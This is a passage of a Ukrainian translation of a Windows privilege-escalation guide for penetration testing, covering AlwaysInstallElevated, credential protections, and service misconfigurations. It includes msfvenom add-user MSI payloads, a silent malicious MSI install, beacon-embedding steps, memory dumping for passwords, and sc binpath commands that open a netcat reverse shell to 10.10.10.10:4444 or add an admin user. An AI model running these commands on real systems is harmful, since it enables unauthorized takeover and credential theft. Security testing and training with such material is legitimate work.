reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

### <span class="translation-source-anchor" id="metasploit-payloads"></span>Корисні навантаження Metasploit

```bash
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi-nouac -o alwe.msi #No uac format
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi -o alwe.msi #Using the msiexec the uac won't be prompted
```

Якщо у вас є сеанс Meterpreter, цю техніку можна автоматизувати за допомогою модуля **`exploit/windows/local/always_install_elevated`**

### PowerUP

Використайте команду `Write-UserAddMSI` з PowerUp, щоб створити в поточному каталозі двійковий файл Windows MSI для підвищення привілеїв. Цей скрипт створює попередньо скомпільований інсталятор MSI, який пропонує додати користувача або групу (тому знадобиться доступ до графічного інтерфейсу):

```
Write-UserAddMSI
```

Просто запустіть створений двійковий файл, щоб підвищити привілеї.

### <span class="translation-source-anchor" id="msi-wrapper"></span>Обгортка MSI

Прочитайте цей посібник, щоб дізнатися, як створити MSI-обгортку за допомогою цього інструмента. Зверніть увагу: у неї можна вбудувати файл «**.bat**», якщо вам **лише** потрібно **виконати** **командні рядки**


{{#ref}}
msi-wrapper.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-wix"></span>Створення MSI за допомогою WIX


{{#ref}}
create-msi-with-wix.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-visual-studio"></span>Створення MSI за допомогою Visual Studio

- **Створіть** за допомогою Cobalt Strike або Metasploit **нове корисне навантаження Windows EXE TCP** у файлі `C:\privesc\beacon.exe`
- Відкрийте **Visual Studio**, виберіть **Створити новий проєкт** і введіть «інсталятор» у поле пошуку. Виберіть проєкт **Майстер інсталяції** і натисніть **Далі**.
- Назвіть проєкт, наприклад **AlwaysPrivesc**, укажіть розташування **`C:\privesc`** , виберіть **розмістити рішення та проєкт в одному каталозі** й натисніть **Створити**.
- Натискайте **Next** , доки не дійдете до кроку 3 із 4 (вибір файлів для включення). Натисніть **Add** і виберіть щойно створене корисне навантаження Beacon. Потім натисніть **Finish**.
- Виділіть проєкт **AlwaysPrivesc** у вікні **Solution Explorer** , а в розділі **Properties** змініть значення **TargetPlatform** з **x86** на **x64**.
  - Є й інші властивості, які можна змінити, наприклад **Автор** і **Виробник** , що може надати встановленій програмі більш легітимного вигляду.
- Клацніть проєкт правою кнопкою миші й виберіть **Перегляд > Спеціальні дії**.
- Клацніть **Install** правою кнопкою миші й виберіть **Add Custom Action**.
- Двічі клацніть **Application Folder**, виберіть файл **beacon.exe** і натисніть **OK**. Це забезпечить запуск корисного навантаження beacon одразу після запуску інсталятора.
- У розділі **Custom Action Properties** змініть значення **Run64Bit** на **True**.
- Нарешті, **зіберіть його**.
  - Якщо з’явиться попередження `File 'beacon-tcp.exe' targeting 'x64' is not compatible with the project's target platform 'x86'`, переконайтеся, що платформу встановлено на x64.

### <span class="translation-source-anchor" id="msi-installation"></span>Встановлення MSI

Щоб виконати **встановлення** шкідливого файлу `.msi` у **фоновому режимі:**

```
msiexec /quiet /qn /i C:\Users\Steve.INFERNO\Downloads\alwe.msi
```

Щоб скористатися цією вразливістю, можна використати: _exploit/windows/local/always_install_elevated_

## <span class="translation-source-anchor" id="antivirus-and-detectors"></span>Антивіруси та засоби виявлення

### <span class="translation-source-anchor" id="audit-settings"></span>Параметри аудиту

Ці параметри визначають, що саме **реєструється**, тож варто звернути на них увагу

```
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System\Audit
```

### WEF

Варто знати, куди надсилаються журнали за допомогою Windows Event Forwarding

```bash
reg query HKLM\Software\Policies\Microsoft\Windows\EventLog\EventForwarding\SubscriptionManager
```

### LAPS

**LAPS** призначено для **керування паролями локальних облікових записів адміністратора**, щоб на комп’ютерах, приєднаних до домену, кожен пароль був **унікальним, випадковим і регулярно оновлювався** . Ці паролі надійно зберігаються в Active Directory, і доступ до них мають лише користувачі з достатніми дозволами, наданими через ACL. Це дає їм змогу переглядати паролі локальних адміністраторів, якщо вони мають відповідні права.


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

### WDigest

Якщо функцію ввімкнено, **паролі зберігаються у відкритому тексті в LSASS** (підсистемі локального органу безпеки).\
[**Докладніше про WDigest на цій сторінці**](../stealing-credentials/credentials-protections.md#wdigest).

```bash
reg query 'HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' /v UseLogonCredential
```

### <span class="translation-source-anchor" id="lsa-protection"></span>Захист LSA

Починаючи з **Windows 8.1**, Microsoft запровадила посилений захист локального органу безпеки (LSA), щоб **блокувати** спроби ненадійних процесів **читати його пам’ять** або впроваджувати код, додатково підвищуючи безпеку системи.\
[**Докладніше про захист LSA тут**](../stealing-credentials/credentials-protections.md#lsa-protection).

```bash
reg query 'HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\LSA' /v RunAsPPL
```

### <span class="translation-source-anchor" id="credentials-guard"></span>Захист облікових даних

**Credential Guard** з’явилася у **Windows 10**. Її призначення — захищати облікові дані, що зберігаються на пристрої, від таких загроз, як атаки pass-the-hash. [**Докладніше про Credential Guard можна дізнатися тут.**](../stealing-credentials/credentials-protections.md#credential-guard)

```bash
reg query 'HKLM\System\CurrentControlSet\Control\LSA' /v LsaCfgFlags
```

### <span class="translation-source-anchor" id="cached-credentials"></span>Кешовані облікові дані

**Облікові дані домену** перевіряються **локальним центром безпеки** (LSA) і використовуються компонентами операційної системи. Коли дані входу користувача перевіряються зареєстрованим пакетом безпеки, зазвичай для цього користувача створюються облікові дані домену.\
[**Докладніше про кешовані облікові дані — тут**](../stealing-credentials/credentials-protections.md#cached-credentials).

```bash
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\MICROSOFT\WINDOWS NT\CURRENTVERSION\WINLOGON" /v CACHEDLOGONSCOUNT
```

## <span class="translation-source-anchor" id="users--groups"></span>Користувачі та групи

### <span class="translation-source-anchor" id="enumerate-users--groups"></span>Перелік користувачів і груп

Перевірте, чи є серед груп, до яких ви належите, такі, що мають цікаві дозволи

```bash
# CMD
net users %username% #Me
net users #All local users
net localgroup #Groups
net localgroup Administrators #Who is inside Administrators group
whoami /all #Check the privileges

# PS
Get-WmiObject -Class Win32_UserAccount
Get-LocalUser | ft Name,Enabled,LastLogon
Get-ChildItem C:\Users -Force | select Name
Get-LocalGroupMember Administrators | ft Name, PrincipalSource
```

### <span class="translation-source-anchor" id="privileged-groups"></span>Привілейовані групи

Якщо ви **належите до привілейованої групи, то, можливо, зможете підвищити привілеї**. Дізнайтеся тут про привілейовані групи та способи зловживання їхніми можливостями для підвищення привілеїв:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### <span class="translation-source-anchor" id="token-manipulation"></span>Маніпуляція токенами

**Дізнайтеся більше** про те, що таке **токен** , на цій сторінці: [**Токени Windows**](../authentication-credentials-uac-and-efs/index.html#access-tokens).\
Перейдіть на цю сторінку, щоб **дізнатися про цікаві токени** та способи зловживання ними:


{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="logged-users--sessions"></span>Користувачі, які ввійшли в систему / сеанси

```bash
qwinsta
klist sessions
```

### <span class="translation-source-anchor" id="home-folders"></span>Домашні папки

```bash
dir C:\Users
Get-ChildItem C:\Users
```

### <span class="translation-source-anchor" id="password-policy"></span>Політика паролів

```bash
net accounts
```

### <span class="translation-source-anchor" id="get-the-content-of-the-clipboard"></span>Отримання вмісту буфера обміну

```bash
powershell -command "Get-Clipboard"
```

## <span class="translation-source-anchor" id="running-processes"></span>Запущені процеси

### <span class="translation-source-anchor" id="file-and-folder-permissions"></span>Дозволи на файли й папки

Перш за все, переглядаючи список процесів, **перевірте, чи немає паролів у командному рядку процесу**.\
Перевірте, чи можете ви **перезаписати якийсь запущений виконуваний файл** , або чи маєте ви дозвіл на запис у папку з цим файлом, щоб скористатися можливими [**атаками підміни DLL**](dll-hijacking/index.html):

```bash
Tasklist /SVC #List processes running and services
tasklist /v /fi "username eq system" #Filter "system" processes

#With allowed Usernames
Get-WmiObject -Query "Select * from Win32_Process" | where {$_.Name -notlike "svchost*"} | Select Name, Handle, @{Label="Owner";Expression={$_.GetOwner().User}} | ft -AutoSize

#Without usernames
Get-Process | where {$_.ProcessName -notlike "svchost*"} | ft ProcessName, Id
```

Завжди перевіряйте, чи не запущені [**налагоджувачі Electron/CEF/Chromium** ; ними можна скористатися для підвищення привілеїв](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md).

Налагоджувальний слухач може працювати недовго, тому його відсутність у знімку пасивного сканування портів не доводить, що його ніколи не було доступно. Співвіднесіть кожен виявлений слухач із його PID, власником процесу та можливістю користувача з нижчими привілеями підключитися до нього; сама лише назва програми або прапорець налагодження не свідчить про можливість виконання коду між користувачами. Звичайне перерахування слід виконувати пасивно, а не надсилати команди налагоджувачу.

**Перевірка дозволів на виконувані файли процесів**

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v "system32"^|find ":"') do (
	for /f eol^=^"^ delims^=^" %%z in ('echo %%x') do (
		icacls "%%z"
2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo.
	)
)
```

**Перевірка дозволів для папок із бінарними файлами процесів (**[**перехоплення DLL**](dll-hijacking/index.html))

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v
"system32"^|find ":"') do for /f eol^=^"^ delims^=^" %%y in ('echo %%x') do (
	icacls "%%~dpy\" 2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users
todos %username%" && echo.
)
```

### <span class="translation-source-anchor" id="snort-dynamic-preprocessor-directories"></span>Каталоги динамічних препроцесорів Snort

Snort 2 може завантажувати спільні бібліотеки з каталогу `dynamicpreprocessor directory`, визначеного в конфігурації, вибраній за допомогою `snort.exe -c <config>`. Для запланованого завдання або служби, що запускає Snort від імені іншого облікового запису, перевірте саме цю конфігурацію та ACL оголошеного каталогу модулів. Якщо ваш токен дає змогу створювати там файли, цей шлях варто перевірити на можливість виконання коду під час наступного завантаження модулів цим завданням або службою. Перевірте ефективні привілеї облікового запису, від імені якого запускається процес, активну конфігурацію, сумісність модулів, а також будь-які обмеження заборони чи спільного доступу; сам факт можливості запису в каталог не свідчить про підвищення привілеїв. [Документація динамічних препроцесорів Snort](https://www.snort.org/documents/dpx-readme) описує завантаження модулів під час виконання.

### <span class="translation-source-anchor" id="privileged-web-service-with-a-writable-document-root"></span>Привілейована вебслужба з доступним для запису кореневим каталогом документів

В інсталяції Apache для Windows порівняйте шлях до виконуваного файла служби та обліковий запис, від імені якого вона запускається, зі значенням `DocumentRoot` в активному файлі `httpd.conf`. Для типової структури XAMPP перевірте файл `C:\xampp\apache\conf\httpd.conf` та ACL налаштованого кореневого каталогу документів, яким часто є `C:\xampp\htdocs`. Якщо користувач із нижчими привілеями може створювати файли в цьому кореневому каталозі, а Apache працює від імені `LocalSystem`, виконання серверного коду може перетнути межу привілеїв хоста. Переконайтеся, що служба запущена, що файли обслуговуються саме з цього шляху та що обробник на сервері обробляє цей тип файлів; сама можливість запису в кореневий каталог підтверджує лише можливість створення файлів. Перевірте ACL, не записуючи пробний файл:

```powershell
Get-CimInstance Win32_Service -Filter "Name='Apache2.4'" | Select-Object Name, State, StartName, PathName
Select-String -Path 'C:\xampp\apache\conf\httpd.conf' -Pattern '^\s*DocumentRoot\s+'
icacls 'C:\xampp\htdocs'
```

У типовій інсталяції WAMP служба може вказувати на версійований файл `C:\wamp64\bin\apache\apache*\bin\httpd.exe` (або `C:\wamp\...` для 32-розрядної структури), а конфігурація розташовуватися поруч, у `conf\httpd.conf`, із кореневим каталогом за замовчуванням `C:\wamp64\www` або `C:\wamp\www`. Перевірте разом точний шлях до виконуваного файла служби, обліковий запис, від імені якого вона запускається, фактичне значення `DocumentRoot` (включно з підстановкою `${INSTALL_DIR}` та перевизначеннями віртуального хоста) і ACL кореневого каталогу. Каталог WAMP, доступний для запису, сам по собі не доводить, що Apache працює від імені `SYSTEM` або виконує переданий файл. [В документації Apache описано, як служба Windows вибирає конфігурацію](https://httpd.apache.org/docs/2.4/platform/windows.html#winnt-service).

### <span class="translation-source-anchor" id="writable-iis-root-and-application-pool-network-identity"></span>Кореневий каталог IIS, доступний для запису, та мережева ідентичність пулу застосунків

Для IIS зіставте фізичний каталог, доступний для запису, з **активним сайтом/застосунком** у `applicationHost.config`, а потім визначте налаштований для нього пул і обробник на сервері. Код, розміщений в обслуговуваному каталозі, виконується від імені пулу лише тоді, коли IIS обробляє цей тип файлів і маршрут доступний. Перш ніж вважати каталог, доступний для запису, засобом виконання коду, перевірте ефективний доступ поточного користувача до створення файлів, стан роботи сайту, обробник і перевизначення для відповідного шляху.

Динамічна компіляція ASP.NET створює окремий шлях для перевірки: згенеровані файли в каталозі компіляції застосунку. За замовчуванням це каталог `Temporary ASP.NET Files` у відповідній інсталяції .NET Framework, але параметр `<compilation tempDirectory>` застосунку може змінити його. [Microsoft описує розташування та підкаталоги для окремих застосунків](https://learn.microsoft.com/en-us/previous-versions/aspnet/ms366723%28v%3Dvs.100%29) і [рекомендує ізолювати каталоги компіляції, якщо пули застосунків не довіряють один одному](https://learn.microsoft.com/en-us/iis/manage/creating-websites/provisioning-iis-7-sites-for-shared-hosting#configuring-aspnet-temporary-compilation-directories). Якщо токен із нижчим рівнем привілеїв може змінювати згенерований вихідний код у кеші **конкретної** програми, визначте, чи перекомпілює ця програма його з ідентичністю [робочого процесу з вищими привілеями](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities). Сам по собі ACL файлу чи каталогу не доводить можливість виконання коду: зіставте кеш з активною програмою, ефективним токеном і ACL, параметрами компіляції, ідентичністю процесу та часом перекомпіляції. Використовуйте лише метадані для читання; не запускайте компіляцію й не змінюйте файли кешу під час переліку.

Пул IIS, налаштований як `ApplicationPoolIdentity` або `NetworkService`, зазвичай автентифікується до ресурсів домену як **обліковий запис комп’ютера-хоста**, хоча його локальний токен може мати низькі привілеї. `LocalSystem` уже має високі привілеї локально й також використовує обліковий запис комп’ютера в мережі; `LocalService` зазвичай надає анонімні мережеві облікові дані. Натомість пул `SpecificUser` використовує налаштований для нього обліковий запис. [Microsoft описує ці типи ідентичностей](https://learn.microsoft.com/en-us/iis/configuration/system.applicationhost/applicationpools/add/processmodel) і [мережеву ідентичність пулу програм](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities). Якщо параметр ідентичності не задано, можуть успадковуватися значення за замовчуванням пулу, які відрізняються в різних поколіннях IIS, тож визначте ефективну конфігурацію, а не вгадуйте її за назвою пулу. Якщо виконання коду відбувається в пулі з мережевою ідентичністю облікового запису комп’ютера, оцініть права **конкретного комп’ютера** в каталозі. Для [DCSync](../active-directory-methodology/dcsync.md) потрібні права реплікації в контексті іменування домену; самого квитка облікового запису комп’ютера чи ролі хоста недостатньо, щоб підтвердити їх наявність. Пасивне перерахування має перевіряти конфігурацію та ACL, не завантажуючи файлів, не ініціюючи мережеву автентифікацію й не запитуючи квитків.

Для читаного обробника ASP.NET, який запускає допоміжний процес, простежте шлях будь-якого значення з запиту крізь автентифікацію, розшифрування, перевірку та формування команди. Обробник, який конкатенує декодований токен у `ProcessStartInfo("cmd", "/c ...")`, може дозволити метасимволам оболонки змінити команду; [Microsoft описує спеціальні символи `cmd`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cmd). З’ясуйте, чи може ненадійний викликач справді впливати на декодоване значення та дістатися обробника, а тоді визначте ефективну ідентичність пулу програм або імперсоновану ідентичність, а також ідентичність дочірнього процесу. Читаного рядка вихідного коду, локального слухача чи самої лише вади формату токена недостатньо, щоб довести виконання команд із підвищеними привілеями. Перевіряйте вихідний код і конфігурацію пулу, не надсилаючи підроблених запитів і не запускаючи допоміжний процес під час пасивного перерахування.

У службі PHP на Windows шлях, контрольований запитом і переданий до [`include` або `require`](https://www.php.net/manual/en/function.include.php), може призвести до виконання PHP-файлу, доступного для запису користувачеві з нижчими привілеями, з ідентичністю робочого процесу. Переконайтеся, що запит може дійти до цього оператора, розв’язаний шлях указує на файл, який користувач із нижчими привілеями може змінити, а робочий процес — прочитати, що застосовні обмеження шляхів PHP дозволяють включення та що робочий процес справді працює з вищими привілеями. Самого локального слухача чи доступного для запису файлу недостатньо, щоб підтвердити цей ланцюжок; під час пасивного перерахування перевіряйте вихідний код, ідентичність служби та ACL файлів, не викликаючи кінцеву точку.

### <span class="translation-source-anchor" id="memory-password-mining"></span>Пошук паролів у пам’яті

Можна створити дамп пам’яті запущеного процесу за допомогою **procdump** із набору Sysinternals. У таких службах, як FTP, **облікові дані зберігаються в пам’яті у відкритому вигляді**; спробуйте створити дамп пам’яті й прочитати облікові дані.

```bash
procdump.exe -accepteula -ma <proc_name_tasklist>
```

### <span class="translation-source-anchor" id="insecure-gui-apps"></span>Незахищені програми з графічним інтерфейсом

**Програми, що працюють від імені SYSTEM, можуть дозволяти користувачеві запускати CMD або переглядати каталоги.**

Приклад: «Довідка та підтримка Windows» (Windows + F1), знайдіть «командний рядок» і натисніть «Клацніть, щоб відкрити командний рядок»

### <span class="translation-source-anchor" id="privileged-project-file-import"></span>Імпорт файлу проєкту з підвищеними привілеями

Програма, яка автоматично відкриває проєкти з каталогу скидання, доступного для запису користувачам із нижчим рівнем привілеїв, перетинає межу довіри до введених даних, працюючи з обліковим записом імпортера. Перевірте **точний шлях, доступний для запису**, процес або завдання, що відкриває його, ефективну ідентичність і збірку аналізатора. [Історична проблема з відкриттям/відновленням проєкту Ghidra](https://github.com/NationalSecurityAgency/ghidra/issues/71) допускала зовнішні XML-сутності в метаданих проєкту; мережева сутність у Windows могла спричинити автентифікацію від імені облікового запису імпортера, якщо це дозволяла [політика вихідних підключень SMB і NTLM](https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-ntlm-blocking). Це потенційний витік облікових даних, а не негайне отримання прав адміністратора: відповідь має бути доступною через окремий авторизований або вразливий шлях, а поточні збірки потрібно оцінювати з урахуванням їхнього фактичного стану виправлень. Не відкривайте спеціально створений проєкт під час пасивного збору даних; перевірте процес імпорту та списки контролю доступу.

## <span class="translation-source-anchor" id="services"></span>Служби

Право об'єкта диспетчера керування службами (SCM) [`SC_MANAGER_CREATE_SERVICE`](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights) відрізняється від прав на наявну службу. Успішний запит лише на читання [`OpenSCManager`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-openscmanagerw) для отримання цього права є приводом для перевірки, але не доказом того, що нова служба зможе запуститися. [`CreateService` повертає дескриптор](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicew) із правами доступу до служби, запитаними під час її створення; під час повторного відкриття служби виконується окрема перевірка доступу, яка може завершитися невдачею, навіть якщо можна було скористатися початковим дескриптором. Окремо перевірте ефективний локальний або віддалений токен, надані права дескриптора, обліковий запис служби, політику запуску та шлях до виконуваного файлу. Не створюйте та не запускайте службу під час пасивного збору даних.

Для віддаленого шляху встановлення служби зіставте ці права SCM зі спільним ресурсом на цільовій системі, куди може записувати **той самий мережевий сеанс входу** , його базовими списками контролю доступу NTFS і локальним шляхом до виконуваного файлу, який може запускати обліковий запис служби. Обліковий запис без прав адміністратора може перетнути цю межу, якщо наявні незвично широкі права SCM і шлях для розміщення файлу; адміністративний спільний ресурс не є обов'язковою передумовою. Сам по собі доступ на запис до спільного ресурсу або лише потенційна можливість створення служби через SCM не доводять, що нова служба може запуститися з вищими привілеями.

Наявна служба може викликати допоміжний виконуваний файл під час запуску, завершення роботи чи іншої події життєвого циклу, навіть якщо цього допоміжного файлу немає в її `ImagePath`. Якщо ім'я допоміжного файлу шукається в каталозі, доступному для запису користувачам із нижчим рівнем привілеїв, а служба працює з вищими привілеями, відсутній файл допоміжної програми може бути кандидатом на заміну — за певних умов. Підтвердьте **фактичний код служби або задокументований виклик допоміжної програми**, визначений шлях до виконуваного файлу та порядок пошуку, права на створення каталогів, ідентичність служби й наявність відповідного тригера життєвого циклу. Каталог служби, доступний для запису, або відсутній файл самі по собі не доводять, що служба завантажує цей файл; під час пасивної перевірки не слід запускати чи зупиняти службу.

Для наявної служби право [`SERVICE_START` дозволяє передавати аргументи в `StartService`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-startservicew); воно відрізняється від [`SERVICE_CHANGE_CONFIG`](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights). Перегляньте код служби або її документований інтерфейс, перш ніж вважати право запуску чимось більшим за право керування. Якщо служба використовує вибраний викликачем аргумент як шлях до журналу чи експорту, перевірте обліковий запис служби, точний ланцюжок передавання аргументу до операції запису, обмеження шляхів і дозволи для **створеного файлу**. Запис у захищений каталог може стати вектором підвищення привілеїв лише за наявності окремого привілейованого споживача або завантажувача, який приймає цей файл; самого лише права запису в журнал або запуску недостатньо. Пасивна інвентаризація не повинна запускати службу або створювати тестовий файл.

Для агента моніторингу NSClient++ файл `nsclient.ini`, доступний для читання, є **підказкою для перевірки конфігурації**: у ньому можуть бути облікові дані для вебдоступу, а `boot.ini` може перенаправляти конфігурацію в інше місце. Перевірте фактичний обліковий запис служби, вебслухач і політику доступу, а також те, чи може автентифікована роль змінювати параметри або скрипти. Для привілейованого виконання додатково потрібні `CheckExternalScripts` (або інший увімкнений шлях виконання), чинне право реєструвати чи змінювати команду та тригер, який запускає її від імені облікового запису служби. Слухач, доступний лише через loopback, усе одно може бути доступним локальному користувачеві, але самі лише шлях до файлу, пароль або слухач не підтверджують наявності таких прав. Переглядайте метадані й дозволи, не показуючи секретів і не викликаючи веб API під час пасивного перерахування. Див. [структуру файлів NSClient++](https://nsclient.org/docs/concepts/file-layout/), [рекомендації щодо безпеки вебдоступу та скриптів](https://nsclient.org/docs/setup/securing/) і [налаштування зовнішніх скриптів](https://nsclient.org/docs/reference/check/CheckExternalScripts/).

Для служби, чий `ImagePath` — `nssm.exe`, перевірте фактичний обліковий запис, від імені якого вона запускається, і значення `HKLM\SYSTEM\CurrentControlSet\Services\<name>\Parameters\Application`: [NSSM зберігає там дочірню програму](https://git.nssm.cc/nssm/nssm/src/96e7f4484a3dc962482c240909fd52b0e0226a60/registry.h), тоді як `AppDirectory` — це налаштований робочий каталог. Перевірте ACL дочірнього виконуваного файла та батьківського каталогу, перш ніж вважати, що дозволи обгортки визначають усі межі безпеки служби. Локальна кінцева точка WCF або SOAP, яку відкриває ця дочірня програма, є окремою підказкою для перевірки: підтвердьте, що користувач із нижчими привілеями може дістатися до слухача, що відповідна операція приймає його дані та що дочірня програма служби виконує небезпечну операцію з вищими привілеями. Сам по собі обліковий запис служби, URL кінцевої точки чи доступний для запису шлях не доводить можливість підвищення привілеїв; не викликайте операції служби під час пасивного перерахування.

Для власної операції WCF відстежте передавання рядка, контрольованого викликачем, до будь-якого середовища виконання PowerShell. [`Pipeline.Commands.AddScript` додає текст скрипту](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.commandcollection.addscript), а [`Pipeline.Invoke` запускає конвеєр](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.pipeline.invoke). [`netTcpBinding` з обліковими даними Windows на транспортному рівні](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/wcf/transport-of-nettcpbinding) автентифікує клієнта, але дозвіл на виклик **конкретної** операції та ефективні облікові дані середовища виконання потрібно перевіряти окремо. Шлях від даних, контрольованих користувачем із нижчими привілеями, до `AddScript` у контексті вищих привілеїв служби є межею виконання коду; самі лише відкритий порт, автентифікований клієнт або невикористовуваний метод у сторонній збірці цього не доводять. Статично перевірте розгорнуту службу, контракт, налаштування авторизації та уособлення, не викликаючи кінцеву точку під час перерахування.

Тригери служб дають Windows змогу запускати службу за певних умов (активність іменованого каналу або кінцевої точки RPC, події ETW, доступність IP-адреси, підключення пристрою, оновлення GPO тощо). Навіть без права SERVICE_START часто можна запустити привілейовані служби, активувавши їхні тригери. Опис методів перерахування й активації наведено тут:

-
{{#ref}}
service-triggers.md
{{#endref}}

### <span class="translation-source-anchor" id="visual-studio-diagnostic-collector-service"></span>Служба збору діагностичних даних Visual Studio

Інсталяції Visual Studio із засобами C/C++ можуть містити `VSStandardCollectorService150` — службу діагностики, налаштовану для запуску від імені `LocalSystem`. У [CVE-2024-20656](https://www.mdsec.co.uk/2024/01/cve-2024-20656-local-privilege-escalation-in-vsstandardcollectorservice150-service/) для перенаправлення скидання DACL служби використали перегони між junction і посиланням диспетчера об’єктів. Продемонстроване підвищення привілеїв також вимагало наявності працездатного шляху відновлення MSI пакета Visual Studio Setup WMI Provider та його цілі `C:\ProgramData\Microsoft\VisualStudio\SetupWMI\MofCompiler.exe`. Компонент виправили в січні 2024 року.

Для пасивного первинного аналізу перевірте обліковий запис і шлях до виконуваного файла цієї служби, з’ясуйте, чи існує шлях до компілятора Setup WMI, і перевірте, чи встановлений компонент має потрібне виправлення. Сам факт наявності запису служби, версії продукту Visual Studio або файла компілятора не доводить, що система вразлива. Для перевірки не потрібно запускати службу чи відновлювати її.

Отримайте список служб:

```bash
net start
wmic service list brief
sc query
Get-Service
```

### <span class="translation-source-anchor" id="permissions"></span>Дозволи

Для отримання інформації про службу можна скористатися **sc** .

```bash
sc qc <service_name>
```

Рекомендується скористатися виконуваним файлом **accesschk** із пакета _Sysinternals_ , щоб перевірити необхідний рівень привілеїв для кожної служби.

```bash
accesschk.exe -ucqv <Service_Name> #Check rights for different groups
```

Рекомендується перевірити, чи можуть «Автентифіковані користувачі» змінювати будь-яку службу:

```bash
accesschk.exe -uwcqv "Authenticated Users" * /accepteula
accesschk.exe -uwcqv %USERNAME% * /accepteula
accesschk.exe -uwcqv "BUILTIN\Users" * /accepteula 2>nul
accesschk.exe -uwcqv "Todos" * /accepteula ::Spanish version
```

[Звідси можна завантажити accesschk.exe для XP](https://github.com/ankh2054/windows-pentest/raw/master/Privelege/accesschk-2003-xp.exe)

### <span class="translation-source-anchor" id="enable-service"></span>Увімкнення служби

Якщо ви отримуєте цю помилку (наприклад, для SSDPSRV):

_Сталася системна помилка 1058._\
_Не вдалося запустити службу: її вимкнено або з нею не пов’язано жодного ввімкненого пристрою._

Її можна ввімкнути за допомогою команди

```bash
sc config SSDPSRV start= demand
sc config SSDPSRV obj= ".\LocalSystem" password= ""
```

**Зверніть увагу: для роботи служби upnphost потрібна служба SSDPSRV (у XP SP1)**

**Ще один обхідний спосіб** цієї проблеми — виконати:

```
sc.exe config usosvc start= auto
```

### <span class="translation-source-anchor" id="modify-service-binary-path"></span>**Змінення шляху до двійкового файла служби**

Якщо група «Автентифіковані користувачі» має дозвіл **SERVICE_ALL_ACCESS** для служби, можна змінити її виконуваний двійковий файл. Щоб змінити його й виконати команду **sc**:

```bash
sc config <Service_Name> binpath= "C:\nc.exe -nv 127.0.0.1 9988 -e C:\WINDOWS\System32\cmd.exe"
sc config <Service_Name> binpath= "net localgroup administrators username /add"
sc config <Service_Name> binpath= "cmd \c C:\Users\nc.exe 10.10.10.10 4444 -e cmd.exe"

sc config SSDPSRV binpath= "C:\Documents and Settings\PEPE\meter443.exe"
```

### <span class="translation-source-anchor" id="restart-service"></span>Перезапуск служби

```bash
wmic service NAMEOFSERVICE call startservice
net stop [service name] && net start [service name]
```

Підвищити привілеї можна завдяки різним дозволам:

- **SERVICE_CHANGE_CONFIG**: дає змогу змінити конфігурацію двійкового файла служби.
- **WRITE_DAC**: дає змогу змінювати дозволи, а отже, і конфігурацію служби.
- **WRITE_OWNER**: Дозволяє отримати право власності та змінювати дозволи.
- **GENERIC_WRITE**: Надає успадковану можливість змінювати конфігурації служб.
- **GENERIC_ALL**: Також надає успадковану можливість змінювати конфігурації служб.

Для виявлення цієї вразливості та її експлуатації можна скористатися _exploit/windows/local/service_permissions_ .

### <span class="translation-source-anchor" id="services-binaries-weak-permissions"></span>Недостатні дозволи на бінарні файли служб

Якщо служба працює від імені **`LocalSystem`**, **`LocalService`**, **`NetworkService`** або привілейованого доменного облікового запису, але **користувачі з низькими привілеями можуть змінювати EXE-файл служби або його батьківську папку**, службу часто можна перехопити, **замінивши бінарний файл і перезапустивши службу**.

**Перевірте, чи можете ви змінити виконуваний службою двійковий файл** або чи маєте **дозвіл на запис до папки** , у якій розташовано двійковий файл ([**перехоплення DLL**](dll-hijacking/index.html)).\
Отримати шлях до кожного бінарного файлу, який запускає служба, можна за допомогою **wmic** (не з system32), а потім перевірити дозволи за допомогою **icacls**:

```bash
for /f "tokens=2 delims='='" %a in ('wmic service list full^|find /i "pathname"^|find /i /v "system32"') do @echo %a >> %temp%\perm.txt

for /f eol^=^"^ delims^=^" %a in (%temp%\perm.txt) do cmd.exe /c icacls "%a" 2>nul | findstr "(M) (F) :\"
```

Також можна скористатися **sc** і **icacls**:

```bash
sc qc <service_name>
icacls "C:\path\to\service.exe"

sc query state= all | findstr "SERVICE_NAME:" >> C:\Temp\Servicenames.txt
FOR /F "tokens=2 delims= " %i in (C:\Temp\Servicenames.txt) DO @echo %i >> C:\Temp\services.txt
FOR /F %i in (C:\Temp\services.txt) DO @sc qc %i | findstr "BINARY_PATH_NAME" >> C:\Temp\path.txt
```

Шукайте небезпечні ACL, надані **`Everyone`**, **`BUILTIN\Users`** або **`Authenticated Users`**, особливо **`(F)`**, **`(M)`**, або **`(W)`** для виконуваного файлу служби чи каталогу, у якому він міститься. Практична схема зловживання:<sup>[[27]](#references)</sup>

1. Перевірте обліковий запис служби та шлях до виконуваного файлу за допомогою `sc qc <service_name>`.
